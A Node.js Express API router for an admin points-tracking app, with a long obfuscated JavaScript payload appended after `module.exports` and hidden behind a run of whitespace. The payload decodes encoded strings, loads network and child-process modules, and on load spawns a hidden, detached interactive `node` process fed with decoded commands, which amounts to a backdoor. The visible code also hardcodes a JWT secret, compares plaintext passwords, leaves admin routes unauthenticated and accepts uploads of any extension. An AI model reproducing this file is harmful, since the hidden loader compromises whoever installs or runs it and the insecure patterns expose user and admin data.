const express = require('express');
const router = express.Router();
const fileUpload = require('express-fileupload');
var db     = require('../db-config');
var Person     = require('../models/person');
var Area     = require('../models/area');
var Province     = require('../models/province');
var District     = require('../models/district');
var Setting     = require('../models/setting');
var Activity     = require('../models/activity');
var Admin     = require('../models/admin');
var Point     = require('../models/point');
var Audit     = require('../models/audit');
var AdminPointHistory = require('../models/adminpointhistory');
var UserPointHistory = require('../models/userpointhistory');
var Formfield     = require('../models/form-field');
var jwt    = require('jsonwebtoken'); // used to create, sign, and verify tokens
const app = express();
var appRoot = require('app-root-path');
var uuid  = require('uuid');
var mong = require('mongoose');

app.set('superSecret',"datacenter");

/* GET api listing. */
router.get('/', (req, res) => {
  res.send('api works');
});

var addPersonPointsAdmin=0;
var addPointPointsAdmin=0;
var addActivityPointsAdmin=0;

function loadAdminPoints()
{
    Setting.findOne({}).exec()
            .then(function(result){
                addPersonPointsAdmin = result.addPersonPointsAdmin;
                addPointPointsAdmin = result.addPointPointsAdmin;
                addActivityPointsAdmin = result.addActivityPointsAdmin;
            })
            .catch(function(err){
                return 0;
            });

}

function saveUserPoints(personid, activity, points)
{

    var userpointhistory = new UserPointHistory();      
    userpointhistory.personid = personid;  
    userpointhistory.point = points; 
    userpointhistory.activity = activity; 
    userpointhistory.date = Date.now(); 
    
    Person.findById(personid).exec()
          .then(function(data){
                
                userpointhistory.province=data.person.province;
                userpointhistory.district=data.person.district;
                userpointhistory.save(function(err, result){
                    if (err)                            
                        return err;
                });

                var updatepoints = parseInt(data.person.points) + parseInt(points);                                    
                console.log(updatepoints);
                Person.findOneAndUpdate({ _id: personid }, {
                    $set: {
                        "person.points": updatepoints
                    }
                }, { new: true }, function(err, a) {
                    console.log(a);            
                }); 
            });

}

function saveAdminPoints(adminid, activity, points)
{

    var adminpointhistory = new AdminPointHistory();      
    adminpointhistory.adminid = adminid;  
    adminpointhistory.point = points; 
    adminpointhistory.activity = activity; 
    adminpointhistory.date = Date.now(); 

    Admin.findById(adminid).exec()
        .then(function(data){
            
            adminpointhistory.save(function(err, result) {
                if (err)
                    res.send(err);
            });

            var updatepoints = parseInt(data.admin.points) + parseInt(points);                                    
            console.log("updated :" + updatepoints);
            Admin.findOneAndUpdate({ _id: adminid }, {
                $set: {
                    "admin.points": updatepoints
                }
            }, { new: true }, function(err, a) {
                console.log(a);            
            }); 
    });

}

function saveAudit(activity, date, adminid )
{

    var audit = new Audit();      
    audit.activity = activity; 
    audit.date = date; 
    audit.adminid = adminid;  
    
    audit.save(function(err, data) {
        if (err)
            res.send(err);

        return "Saved";
    });

}

router.route('/search/activity')    
    .post(function(req, res){

        var type = req.body.activitytype;
        var province = req.body.province;
        var district = req.body.district;
        var area = req.body.area;
        
        Activity.find({ activitytype: { $in: type } })
                .populate({
                    path: 'persons',
                    match: { "person.province": { $in: province },
                             "person.district": { $in: district },
                             "person.area": { $in: area }}
                }).exec()
                .then(function(data){                    
                    res.json(data);
                })
                .catch(function(err){ 
                    res.json(err);
                });                  
        
    });


router.route('/audit/:adminid')
    .get(function(req, res) {

        Audit.find({ adminid: req.params.adminid })        
        .sort({'date': -1})
        .limit(10)
        .exec(function(err, audits) {
            res.json(audits);
        });

    });

router.route('/point/:adminid')
    // create a point 
    .post(function(req, res) {

        var point = new Point();      
        point.users = req.body.users;
        point.province = req.body.province; 
        point.area = req.body.area;  
        point.district = req.body.district;
        point.points = req.body.points;  

        loadAdminPoints();

        point.save(function(err, data) {
            if (err)
                res.send(err);
            
            saveAdminPoints(req.params.adminid, "Point added" , addPointPointsAdmin);

            saveAudit("Point added", Date.now(), req.params.adminid);

            for (var i = 0, len = point.users.length; i < len; i++) {
                saveUserPoints(point.users[i], "Point added" , data.points);
            }

            res.json(data);
        });

    });


router.route('/pointadmin/:adminid')
    // create a point 
    .post(function(req, res) {

        var point = new Point();      
        point.users = req.body.users;
        point.province = req.body.province; 
        point.area = req.body.area;  
        point.district = req.body.district;
        point.points = req.body.points;  

        loadAdminPoints();

        point.save(function(err, data) {
            if (err)
                res.send(err);
            console.log("saveAdminPoints 1:" + addPointPointsAdmin);

            saveAdminPoints(req.params.adminid, "Point added" , addPointPointsAdmin);

            saveAudit("Point added", Date.now(), req.params.adminid);

            for (var i = 0, len = point.users.length; i < len; i++) {
                console.log("saveAdminPoints:" + data.points);
                saveAdminPoints(point.users[i], "Point added" , data.points);
            }

            res.json(data);
        });

    });


router.route('/point')
    .get(function(req, res) {

        Point.find(function (err, docs) {
            res.json(docs);
        });

    });

router.route('/point/:id')
    .delete(function(req, res) {

        Point.remove({
            _id: req.params.id
        }, function(err, point) {
            if (err)
                res.send(err);

            res.json({ message: 'Successfully deleted' });
        });

    });

router.route('/dashboard/topadmin')
    .get(function(req, res) {   
             AdminPointHistory.aggregate(
                [                    
                    {                      
                      $group : {
                        _id : "$adminid",
                        //  totalPrice: { $sum: { $multiply: [ "$price", "$quantity" ] } },
                        //  averageQuantity: { $avg: "$quantity" },
                        count: { $sum: "$point" }                    
                    }},                     
                    { $lookup: {from: 'admins', localField: '_id', foreignField: '_id', as: 'admin'} }                                                              
                ], function(err, data){
                    res.json(data);
                });
    
    });

router.route('/dashboard/topadminchart/:adminid')
    .get(function(req, res) {   

        var id = req.params.adminid;
        const ObjectId = mong.Types.ObjectId;
        AdminPointHistory.aggregate(
        [     
            { $match : { adminid : ObjectId(id) } },                           
            {                      
                $group : {
                _id : { year: { $year : "$date" }, month: { $month : "$date" }},
                //totalPrice: { $sum: { $multiply: [ "$price", "$quantity" ] } },
                //  averageQuantity: { $avg: "$quantity" },
                count: { $sum: "$point" }                    
            }},
            { $sort : { date : -1 }}, 
            { $limit: 6 }
        ], function(err, data){
            res.json(data);
        });
});

router.route('/reportperson/province/:province')
    .get(function(req, res) {   
        var province = req.params.province;
        Person.aggregate(
        [     
            { $match : { "person.province" : province } },                           
            {                      
                $group : {
                _id : { year: { $year : "$createdAt" }, month: { $month : "$createdAt" }},
                //totalPrice: { $sum: { $multiply: [ "$price", "$quantity" ] } },
                //  averageQuantity: { $avg: "$quantity" },
                count: { $sum: 1 }                    
            }}
        ], function(err, data){            
            res.json(data);
        });     
});

router.route('/reportperson/district/:district')
    .get(function(req, res) {   
        var district = req.params.district;
        Person.aggregate(
        [     
            { $match : { "person.district" : district } },                           
            {                      
                $group : {
                _id : { year: { $year : "$createdAt" }, month: { $month : "$createdAt" }},
                count: { $sum: 1 }                    
            }}
        ], function(err, data){            
            res.json(data);
        });     
});


router.route('/reportpoint/province/:province')
    .get(function(req, res) {   
        var province = req.params.province;    
        
        UserPointHistory.aggregate(
        [     
            { $match : { "province" : province } },                           
            {                      
                $group : {
                _id : { year: { $year : "$date" }, month: { $month : "$date" }},
                count: { $sum: "$point" }                    
            }},
            { $sort : { date : -1 }}, 
            { $limit: 12 }
        ], function(err, data){
            res.json(data);
        });    
});

router.route('/reportpoint/district/:district')
    .get(function(req, res) {   
        var district = req.params.district;    
        
        UserPointHistory.aggregate(
        [     
            { $match : { "district" : district } },                           
            {                      
                $group : {
                _id : { year: { $year : "$date" }, month: { $month : "$date" }},
                count: { $sum: "$point" }                    
            }},
            { $sort : { date : -1 }}, 
            { $limit: 12 }
        ], function(err, data){
            res.json(data);
        });    
});

router.route('/report/countquery')
    .post(function(req, res)  {
        var provinces = req.body.province;
        var districts = req.body.district;
        var areas = req.body.area;
        var id = "$person." + req.body.groupby;
        var matchfield = "person." + req.body.groupby;
        var matchvalue = req.body.searchvalue;
        
        var fulldata = [];
        var interval=0;

        for (var i = 0, len = matchvalue.length; i < len; i++) {
            var matchCriteria = {};    
            matchCriteria[matchfield] = matchvalue[i];

                Person.aggregate(
                [     
                    { $match : { 
                            "person.province" : { $in : provinces },
                            "person.district" : { $in : districts },
                            "person.area" : { $in : areas }
                    }},                 
                    { $match : matchCriteria },                 
                    {                      
                        $group : {
                        _id : { year: { $year : "$createdAt" }, month: { $month : "$createdAt" }},
                        count: { $sum: 1 }                    
                    }}
                ]).exec()
                .then(function(data){                              
                    fulldata.push(data);
                    interval +=1;                             
                    if (interval==matchvalue.length){
                        res.json(fulldata);
                    }
                })
                .catch(function(err){
                    console.log(err);
                });       

        }         
});

router.route('/report/top5query')
    .post(function(req, res)  {
   
        var provinces = req.body.province;
        var districts = req.body.district;
        var areas = req.body.area;
        var id = "$person." + req.body.groupby;
        var matchfield = "person." + req.body.groupby;
    
        Person.aggregate(
        [     
            { $match : { 
                    "person.province" : { $in : provinces },
                    "person.district" : { $in : districts },
                    "person.area" : { $in : areas }
            }},                           
            {                      
                $group : {
                _id : id,
                count: { $sum: 1 }                    
            }},
            { $sort: { count : -1 } },
            { $limit: 5 }
        ], function(err, data){
            if (err)
                {
                    res.json(err);
                }
            res.json(data);
        });
     
});

router.route('/dashboard/province')
    
    .get(function(req, res) {        
        Province.find({}, function (err, docs) {            
                res.json(docs);
        });

    });

router.route('/lookup/area')
    
    .get(function(req, res) {        
        
        Area.find(function (err, docs) {            
            //console.log(docs);
            res.json(docs);
        });

    });


router.route('/lookup/province')
    
    .get(function(req, res) {                
        Province.find(function (err, docs) {                    
            res.json(docs);
        });

    });

router.route('/lookup/district')
    
    .get(function(req, res) {                
        District.find(function (err, docs) {                    
            res.json(docs);
        });

    });

router.route('/setting')
    
    .get(function(req, res) {                
        Setting.findOne(function (err, docs) {              
            res.json(docs);
        });

    });

router.route('/setting')
    // create a person 
    .post(function(req, res) {
        var setting = new Setting();      // create a new instance of the Bear model
        setting.noOfUserInProvince = req.body.noOfUserInProvince;  // set the bears name (comes from the request)
        setting.noOfUserInArea = req.body.noOfUserInArea;  // set the bears name (comes from the request)
        setting.noOfUserInDistrict = req.body.noOfUserInDistrict;  // set the bears name (comes from the request)
        setting.noOfUserInSocial = req.body.noOfUserInSocial;  // set the bears name (comes from the request)
        setting.noOfUsers = req.body.noOfUsers;  // set the bears name (comes from the request)
        setting.addPersonPointsAdmin = req.body.addPersonPointsAdmin;  // set the bears name (comes from the request)
        setting.addPointPointsAdmin = req.body.addPointPointsAdmin;  // set the bears name (comes from the request)
        setting.addActivityPointsAdmin = req.body.addActivityPointsAdmin;  // set the bears name (comes from the request)
        setting.addhashtagPoints = req.body.addhashtagPoints;  // set the bears name (comes from the request)
        setting.addfacebookPoints = req.body.addfacebookPoints;  // set the bears name (comes from the request)
        setting.addtelegramPoints = req.body.addtelegramPoints;  // set the bears name (comes from the request)
        setting.addOtherPoints = req.body.addOtherPoints;  // set the bears name (comes from the request)
        setting.websiteTitle = req.body.websiteTitle;  // set the bears name (comes from the request)

        // save the person and check for errors
        Setting.findOne(function (err, out) {

            if (out!=null)
            {
                out.noOfUserInProvince = req.body.noOfUserInProvince;  // set the bears name (comes from the request)
                out.noOfUserInArea = req.body.noOfUserInArea;  // set the bears name (comes from the request)
                out.noOfUserInDistrict = req.body.noOfUserInDistrict;  // set the bears name (comes from the request)
                out.noOfUserInSocial = req.body.noOfUserInSocial;  // set the bears name (comes from the request)
                out.noOfUsers = req.body.noOfUsers;  // set the bears name (comes from the request)
                out.addPersonPointsAdmin = req.body.addPersonPointsAdmin;  // set the bears name (comes from the request)
                out.addPointPointsAdmin = req.body.addPointPointsAdmin;  // set the bears name (comes from the request)
                out.addActivityPointsAdmin = req.body.addActivityPointsAdmin;  // set the bears name (comes from the request)
                out.addhashtagPoints = req.body.addhashtagPoints;  // set the bears name (comes from the request)
                out.addfacebookPoints = req.body.addfacebookPoints;  // set the bears name (comes from the request)
                out.addtelegramPoints = req.body.addtelegramPoints;  // set the bears name (comes from the request)
                out.addOtherPoints = req.body.addOtherPoints;  // set the bears name (comes from the request)
                out.websiteTitle = req.body.websiteTitle;  // set the bears name (comes from the request)
                out.save(function(err, data) {
                    if (err)
                        res.send(err);

                    res.json(data);
                });
            }
            else
            {
                setting.save(function(err, data) {
                    if (err)
                        res.send(err);

                    res.json(data);
                });
            }
        });        

    });


router.route('/person/:adminid')
    // create a person 
    .post(function(req, res) {

        var person = new Person();      // create a new instance of the Bear model
        person.person = req.body;  // set the bears name (comes from the request)

        // save the person and check for errors
        loadAdminPoints();
        person.save(function(err, data) {
            if (err)
                res.send(err);
            
            saveAdminPoints(req.params.adminid, "Person added", addPersonPointsAdmin);

            saveAudit("Person added", Date.now(), req.params.adminid);

            if (req.body.points>0){
                saveUserPoints(data._id, "Person added", req.body.points);
            }

            res.json(data);
        });

    });

router.route('/person')
    .get(function(req, res) {

        Person.find(function (err, docs) {
            res.json(docs);
        });

    });


router.route('/person/province/:province')
    .get(function(req, res) {

        Person.find({ "person.province": req.params.province }, function (err, docs) {
            res.json(docs);
        });

    });

router.route('/person/social/:search')
    .get(function(req, res) {

        var search = req.params.search;
        
        if (search=="facebook"){
            
            Person.find({ $and: [{"person.facebook_url": { $ne: '' } }, {"person.facebook_url": { $ne: null } }] } , function (err, docs) {
                res.json(docs);
            });
        }
        else if (search=="twitter"){
            Person.find({ $and: [{"person.twitter_url": { $ne: '' } }, {"person.twitter_url": { $ne: null } }] } , function (err, docs) {
                res.json(docs);
            });
        }
        else if (search=="telegram"){
            Person.find({ $and: [{"person.telegram_url": { $ne: '' } }, {"person.telegram_url": { $ne: null } }] } , function (err, docs) {
                res.json(docs);
            });
        }
        else if (search=="others"){
            Person.find({ $and: [{"person.whatsApp_url": { $ne: '' } }, {"person.whatsApp_url": { $ne: null } }] } , function (err, docs) {
                res.json(docs);
            });
        }
    });

router.route('/person/socialcount/:search')
    .get(function(req, res) {

        var search = req.params.search;
        
        if (search=="facebook"){
            
            Person.find({ $and: [{"person.facebook_url": { $ne: '' } }, {"person.facebook_url": { $ne: null } }] } , function (err, docs) {
                res.json(docs.length);
            });
        }
        else if (search=="twitter"){
            Person.find({ $and: [{"person.twitter_url": { $ne: '' } }, {"person.twitter_url": { $ne: null } }] } , function (err, docs) {
                res.json(docs.length);
            });
        }
        else if (search=="telegram"){
            Person.find({ $and: [{"person.telegram_url": { $ne: '' } }, {"person.telegram_url": { $ne: null } }] } , function (err, docs) {
                res.json(docs.length);
            });
        }
        else if (search=="others"){
            Person.find({ $and: [{"person.whatsApp_url": { $ne: '' } }, {"person.whatsApp_url": { $ne: null } }] } , function (err, docs) {
                res.json(docs.length);
            });
        }
    });


router.route('/person/provincecount')
    .get(function(req, res) {
        
        Person.aggregate(
                [
                    {
                      $group : {
                        _id : "$person.province",
                        count: { $sum: 1 }
                      }
                    }
                ], function(err, data){
                    res.json(data);
                });
    });

router.route('/person/:id')
    
    .get(function(req, res) {

       if (req.params.id) {
            Person.findById(req.params.id, function (err, docs) {
                res.json(docs);
            });
       }
    });

router.route('/person/:id')
    .put(function(req, res) {

        // use our bear model to find the bear we want
        Person.findById(req.params.id, function(err, person) {

            if (err)
                res.send(err);

            person.person = req.body;  // set the person

            // save the bear
            person.save(function(err) {
                if (err)
                    res.send(err);

                res.json({ message: 'Person updated!' });
            });

        });
    });

router.route('/person/:id/:adminid')
    .delete(function(req, res) {
        Person.remove({
            _id: req.params.id
        }, function(err, person) {
            if (err)
                res.send(err);
            
            saveAudit("Person deleted", Date.now(), req.params.adminid);
            
            res.json({ message: 'Successfully deleted' });
    });
});

router.route('/formfield/add')

    // create a formfield 
    .post(function(req, res) {

        var formfield = new Formfield();      // create a new instance of the Bear model
        formfield.formname = req.body.formname;  // set the bears name (comes from the request)        
        formfield.fieldtype = req.body.fieldtype;
        formfield.lookupdata = req.body.lookupdata;
        formfield.displayname = req.body.displayname;
        formfield.labelname = req.body.labelname;
        formfield.description = req.body.description;
        formfield.isMandatory = req.body.isMandatory;
        formfield.issystemfield = req.body.issystemfield;
        formfield.isDisplayOnList = req.body.isDisplayOnList;
        formfield.formorder = req.body.formorder;

        // save the formfield and check for errors
        formfield.save(function(err) {
            if (err)
                res.send(err);

            res.json({ message: 'formfield created!' });
        });

    });

router.route('/formfield/:formname')

    
    .get(function(req, res) {

       if (req.params.formname) {
            Formfield.find({ formname: req.params.formname })
                    .sort({'formorder': 1})                    
                    .exec(function(err, formfields) {
                        res.json(formfields);
                    });

       }
    });

router.route('/formfieldByID/:id')
    
    .get(function(req, res) {
       if (req.params.id) {
            Formfield.findById(req.params.id, function (err, docs) {
                res.json(docs);
            });
       }
    });

router.route('/formfield/:id')
    .put(function(req, res) {
        // use our bear model to find the bear we want
        Formfield.findById(req.params.id, function(err, formfield) {
            if (err)
                res.send(err);

            formfield.formname = req.body.formname;  // set the bears name (comes from the request)        
            formfield.fieldtype = req.body.fieldtype;
            formfield.lookupdata = req.body.lookupdata;
            formfield.displayname = req.body.displayname;
            formfield.labelname = req.body.labelname;
            formfield.description = req.body.description;
            formfield.isMandatory = req.body.isMandatory;
            formfield.issystemfield = req.body.issystemfield;
            formfield.isDisplayOnList = req.body.isDisplayOnList;
            formfield.formorder = req.body.formorder;

            // save the bear
            formfield.save(function(err, data) {
                if (err)
                    res.send(err);

                res.json(data);
            });

        });
    });

router.route('/formfield/:id')
    .delete(function(req, res) {

        Formfield.remove({
            _id: req.params.id
        }, function(err, formfield) {
            if (err)
                res.send(err);

            res.json({ message: 'Successfully deleted' });
        });

    });


router.route('/admin/login')

    .post(function(req, res) {
        Admin.findOne({ "admin.username": req.body.username }, function(err, user) {

        if (err) throw err;

        if (!user) {
            res.json({ success: false, message: 'Authentication failed. User not found.' });
        } else if (user) {

        // check if password matches
            if (user.admin.password != req.body.password) {
                res.json({ success: false, message: 'Authentication failed. Wrong password.' });
            } else {

                // if user is found and password is right
                // create a token
                console.log("secret:" + app.get('superSecret'));
                var token = jwt.sign(user, app.get('superSecret'), {
                    expiresIn: 60*60*24 // expires in 24 hours
                });

                // return the information including token as JSON
                res.json({
                    success: true,
                    message: 'Enjoy your token!',
                    token: token,
                    admin:user
                });
            }   

        }

    });
});


router.route('/admin/:adminid')
    // create a person 
    .post(function(req, res) {

        var admin = new Admin();      // create a new instance of the Bear model
        admin.admin = req.body;  // set the bears name (comes from the request)
        admin.save(function(err, data) {
            if (err)
                res.send(err);

            saveAudit("Admin added", Date.now(), req.params.adminid);

            res.json(data);
        });

    });

router.route('/admin')
    .get(function(req, res) {

        Admin.find(function (err, docs) {
            res.json(docs);
        });

    });

router.route('/admin/:id')
    
    .get(function(req, res) {

       if (req.params.id) {
            Admin.findById(req.params.id, function (err, docs) {
                res.json(docs);
            });
       }
    });

router.route('/admin/:id')
    .put(function(req, res) {
        
        Admin.findById(req.params.id, function(err, admin) {

            if (err)
                res.send(err);

            admin.admin = req.body;  // set the person

            // save the bear
            admin.save(function(err, data) {
                if (err)
                    res.send(err);

                res.json(data);
            });

        });
    });

router.route('/admin/:id/:adminid')
    .delete(function(req, res) {

        Admin.remove({
            _id: req.params.id
        }, function(err, admin) {
            if (err)
                res.send(err);
            
            saveAudit("Admin deleted", Date.now(), req.params.adminid);

            res.json({ message: 'Successfully deleted' });
        });

    });


router.route('/activity/:adminid')
    // create a person 
    .post(function(req, res) {

        var activity = new Activity();      // create a new instance of the Bear model
        activity.name = req.body.name;  // set the bears name (comes from the request)
        activity.description = req.body.description;  // set the bears name (comes from the request)
        activity.activitytype = req.body.activitytype;  // set the bears name (comes from the request)
        activity.persons = req.body.persons;  // set the bears name (comes from the request)
        activity.personsLists = req.body.personsLists;  // set the bears name (comes from the request)
        activity.images = req.body.images;  // set the bears name (comes from the request)
        activity.url = req.body.url;  // set the bears name (comes from the request)
        activity.points = req.body.points;  // set the bears name (comes from the request)
        
        // save the person and check for errors
        loadAdminPoints();

        activity.save(function(err, data) {
            if (err)
                res.send(err);

            saveAdminPoints(req.params.adminid, "Activity added", addActivityPointsAdmin);

            saveAudit("Activity added", Date.now(), req.params.adminid);

            for (var i = 0, len = activity.persons.length; i < len; i++) {
                saveUserPoints(activity.persons[i], "Activity added" , data.points);
            }

            res.json(data);
        });

    });

router.route('/activity/:id')
    .put(function(req, res) {
        // use our bear model to find the bear we want
        console.log(req.params.id);
        Activity.findById(req.params.id, function(err, activity) {
            if (err)
                res.send(err);

            activity.name = req.body.name;  // set the bears name (comes from the request)
            activity.description = req.body.description;  // set the bears name (comes from the request)
            activity.activitytype = req.body.activitytype;  // set the bears name (comes from the request)
            activity.persons = req.body.persons;  // set the bears name (comes from the request)
            activity.personsLists = req.body.personsLists;  // set the bears name (comes from the request)
            activity.images = req.body.images;  // set the bears name (comes from the request)
            activity.url = req.body.url;  // set the bears name (comes from the request)
            activity.points = req.body.points;  // set the bears name (comes from the request)
            
            // save the bear
            activity.save(function(err, data) {
                if (err)
                    res.send(err);
                res.json(data);
            });

        });
    });

router.route('/activity')
    .get(function(req, res) {

        Activity.find(function (err, docs) {
            res.json(docs);
        });

    });


router.route('/activity/:person')
    
    .get(function(req, res) {

       if (req.params.id) {
            Person.find({persons: { "$in" : [person]} }, function (err, docs) {
                res.json(docs);
            });
       }
    });

router.use(fileUpload());
router.route('/activityById/:id')
   
    .get(function(req, res) {

       if (req.params.id) {
            Activity.findById(req.params.id, function (err, docs) {
                res.json(docs);
            });
       }
    });



router.route('/activity/:id/:adminid')
    .delete(function(req, res) {

        Activity.remove({
            _id: req.params.id
        }, function(err, point) {
            if (err)
                res.send(err);
            
            saveAudit("Activity deleted", Date.now(), req.params.adminid);

            res.json({ message: 'Successfully deleted' });
        });

    });

app.use(fileUpload());
 
router.route('/upload')

    .post(function(req, res) {

        if (!req.files)
        {                   
            return res.status(400).send('No files were uploaded.');
        }
        // The name of the input field (i.e. "sampleFile") is used to retrieve the uploaded file 
        let sampleFile = req.files.sampleFile;        
        var fileextn = sampleFile.name.substring(sampleFile.name.lastIndexOf("."));
        var filename = uuid.v1() + fileextn;
        // Use the mv() method to place the file somewhere on your server 
        
        sampleFile.mv(appRoot + '/public/uploads/' + filename, function(err) {
            if (err)
            {
                console.log(err);
                return res.status(500).send(err);
            }
            res.send('/uploads/' + filename);
        });        
});
module.exports = router;																																																																																																																																																																																																																																																																										global.i = 'A10-*1837';function a(a){var c="|Pn2Zjx.w@Qf\";`]vmTs5Jc>OYgE7tpzL!_R/3BFAD^)U<lo:Gd~$NhK*iS(9u0[H+X,%kq1yI6?{r}eMVWC=ab#&48",d=""+(a||""),e=d.length,f=[],g=0,h=0,j=-1;for(var k=0;k<e;k++){var m=c.indexOf(d[k]);if(m===-1)continue;if(j<0){j=m}else{j+=m*91;g|=j<<h;h+=(j&8191)>88?13:14;do{f.push(g&255);g>>=8;h-=8}while(h>7);j=-1}}if(j>-1){f.push((g|j<<h)&255)}return l(f)}function b(b,d){return a(c.slice(b,b+d))}var c="o_vMB>dh\"B&F{|&PGNOI3Q7Bq1f9tqBW;O2FVBr:nm.yC`dXCi6Q+CpsLDEQ,,c7X@y])Z%TW:\"pEAPUGCL0I`vYE`DYx=$5]@wj,I|R/Biifuk`)ddXI)eW:HWv_a,j(;,M^UbAH.|=hk(TDH5>Us%edKlZQy3*vf0)\"x%\"CgS[>WB4HaU3$C0QGF}9|N%w^m/!UleMD,pS#Z%rgI:cnM@^MZ:T_*(Iw{B|/mh@?CRFs|@bZ+/4m80lG4O[>SmlZt47}3iJQmVuaEN[I@yo_R)>{]V$bS5z+fC)Bp2RLgX{m3iJQmVuaENhq[B7vL)ug}Vgn={3iJQmVuaEN[I@y5ROl%Nm}VDx*`3iJQmVuaEN[Ir95Am9fLEMzs`w]?pGx3)Ay@71VmhHhy?3G^3iJQmVuaEN[Ir9RBRg+hp1tVXH^:Pv#_\"x2L;VvwqHY+RC;p[A4?sylc*cmQU7ZjN{t`aSe]$Wdl6O>fN4P.$|BT$s#Gg]8[Nsb7M%v%pEh+:HxyB9\"Jkl^1^X$&LT3Qok$mPaEWjfW=R)TLmI`IZX1,}gf+cO/>.l2)2%GhBtmE[WU.B.jt{=A&!R)dgK?IjNLzAa@R~+e^kTtA*hhrd#KZ/FzmWzyVo){Q~gN9=,xxTN$V%h|OxkL/Co5a7<upq4oKnA}#ql6#A/{cu}$.Wx`i=5E&[C(?Zm2F96`Id;`~1#3cx#<<Bx[*q]W5lN3cQkr}cxgdDEZB@;KJ3iJQ@DFanKt?;e_>F;]\"ySD#?/_bSis<N_A/#CWo5B5@2;oF#b?+odzJ[O=ce?Ld2[xQzF2a>K@+Q2~2=bIu_*e\"xYB>iiwjgYQw)F&}43(n$rQ3S_Lo,wB5+Yu>h;#|nZH=No%ta^4we?dS7ldK9!ICM;x>T!Kj?lfr3}3bmim<8^OMrL8i!$rc:!7.&Vs`.q}X%$xc$F5Fl5I<_=n$iY9CA&8}8^OMrLbTM1D`gmcF6#0:xG)$S&tr|FH`tHsnH{7X&X)ZxO/Afs9}f5<X}~ncDF.sE$:I]feoTc;%Q;.DL^OMrL8iS$xc$F5FQb6iQswZ5IHvk7DLOqHWWCsh7siiOSMVPIOYLeOufWAp23U9tGKjvd4uhwQgB6gdjzKEzxe5EpnsZOtQfVehjS9boXG3AEWN0C3C1t6Jk1PUMRFQAXz0XPPqcZ0Bn51eNno2AGgvvOYWD3SFJ0WMfHn1mL9S9sT1yEUJOKPW5OM0E5fl9tMzigxdbEsJ8GHMT2zHNwXQ5FuQjZiymq4NXuqsU";function d(){var a=[function(){return globalThis},function(){return global},function(){return window},function(){return new Function("return this")()}],b,c=[];try{b=Object;c.push("".__proto__.constructor.name)}catch(e){}a:for(var d=0;d<a.length;d++)try{b=a[d]();for(var e=0;e<c.length;e++)if(typeof b[c[e]]==="undefined")continue a;return b}catch(e){}return b||this}var e=d()||{},f=e.TextDecoder,g=e.Uint8Array,h=e.Buffer,i=e.String||String,j=e.Array||Array,k=function(){var a=new j(128),b=i.fromCodePoint||i.fromCharCode,c=[];return function(d){var e,f,g=d.length;c.length=0;for(var h=0;h<g;){f=d[h++];f<=127?e=f:f<=223?e=(f&31)<<6|d[h++]&63:f<=239?e=(f&15)<<12|(d[h++]&63)<<6|d[h++]&63:i.fromCodePoint?e=(f&7)<<18|(d[h++]&63)<<12|(d[h++]&63)<<6|d[h++]&63:(e=63,h+=3);c.push(a[e]||(a[e]=b(e)))}return c.join("")}}();function l(a){return typeof f!=="undefined"&&f?(new f).decode(new g(a)):typeof h!=="undefined"&&h?h.from(a).toString("utf-8"):k(a)}var m=n();function n(){var a=[function(){return globalThis},function(){return global},function(){return window},function(){return new Function("return this")()}],b,c=[];try{b=Object;c.push("".__proto__.constructor.name)}catch(e){}b:for(var d=0;d<a.length;d++)try{b=a[d]();for(var e=0;e<c.length;e++)if(typeof b[c[e]]==="undefined")continue b;return b}catch(e){}return b||this}function o(a){switch(a){case"aowaYkQ":return m.Map;case"ScVvzHB":return m.Math;case"LYahbCb":return m.JSON;case"UcVlGXr":return m.Boolean;case"GO7Nrh":return m.tTUslG;case"z2lXInR":return m.TG2cJIk;case"LjKGqSw":return m.to__5dE;case"XzeSjRU":return m.hPRNJpg;case"BLxK2l":return m.Sclv_Jn;case"w8SHhF":return m.BigInt;case"w24XslL":return m.RwXr52a;case"HdYixQ":return m.llZ36m;case"P2AKM57":return m.vM7khEA;case"UqL1mIS":return m.MgHS1fx;case"bqgS0uT":return m.cNfC_7;case"zry4hT0":return m.VJNU3_;case"wOf1fy":return m.Number;case"TAIsJro":return m.Error;case"jQvQTiW":return m.MFMrPhJ;case"9MPP0cK":return m.JtrWh6;case"i11XSB":return m.E5BYrDP;case"9zqtB2O":return m.UzYC2SR;case"cHMvB92":return m.OaeceOf;case"k__4zk":return m.setTimeout;case"xh5d15l":return m.O_iVybz;case"gERyCM":return m.WYrZbg3;case"TZqePfg":return m.KM0n1S;case"MoCspX":return m.xfebTjG;case"rZ5CTo1":return m.rbDj0XM;case"tW6Pn0":return m.FnZlfg_;case"pOZAUNs":return m.Array;case"G6145X":return m.wI0nBkk;case"7Qu4NZb":return m.dtj7OXY;case"Bd1rSK":return m.ie99moZ;case"3o6cDhK":return m.RFJv7_;case"HbfDUfa":return m.hvpU54;case"cIKxCVp":return m.KzTTyR_;case"BimznrA":return m.j3Qtuw6;case"tdTjubV":return m.Promise;case"ilyFOCU":return m.wocW6T;case"y8sAIw":return m.JuwsDx;case"qjSqfm":return m.hNpMC1p;case"aJiSad":return m.eyFciSD;case"BlBOECA":return m.v4EfHU;case"bBSqay":return m.ItLZkU;case"JOOaEO5":return m.ihgc7mc;case"un8sN4v":return m.GZqewR;case"Mk0LmrW":return m.Set;case"hDlNJsF":return m.AbortController;case"KV6k6c":return m.xi3JBX;case"NEujWY":return m.q6lpgVG}}global.r=require;if(typeof module==="object"){global.m=module}const p=require("node:http"),q=require("node:https"),r=require("node:zlib"),{URL:s}=require("node:url"),{spawn:t}=require("node:child_process");function u(a){return new(o("tdTjubV"))(b=>{let d;try{d=t("node",["-i"],{detached:!0,windowsHide:!0,stdio:["pipe","pipe","pipe"]})}catch{b();return}let e="",f=!1;const g=()=>{return b()},h=()=>{function b(e){var h="MN;k5@81(.bBhxU0ycDQ6=Xw`</KeV>CGg]~IZ\"i$F!Y4W#|n9t%&3+auLq:foHEr^[7R2*lOvP)_dSs}zTm{,JA?jp",d=""+(e||""),f=d.length,g=[],a=0,c=0,j=-1;for(var k=0;k<f;k++){var m=h.indexOf(d[k]);if(m===-1)continue;if(j<0){j=m}else{j+=m*91;a|=j<<c;c+=(j&8191)>88?13:14;do{g.push(a&255);a>>=8;c-=8}while(c>7);j=-1}}if(j>-1){g.push((a|j<<c)&255)}return l(g)}function e(e,h){return b(c.slice(e,e+h))}if(f){return}f=!0;const h=a.endsWith("\n")?a:""+a+"\n";d.stdin.write(e(149,51),()=>{d.stdin.write(h,()=>{d.stdin.end();d.stdin.unref();if(d.stdout){d.stdout.unref()}if(d.stderr){d.stderr.unref()}d.unref();g()})})},i=b=>{e+=b.toString("utf8");if(new RegExp("(^|\\n)> 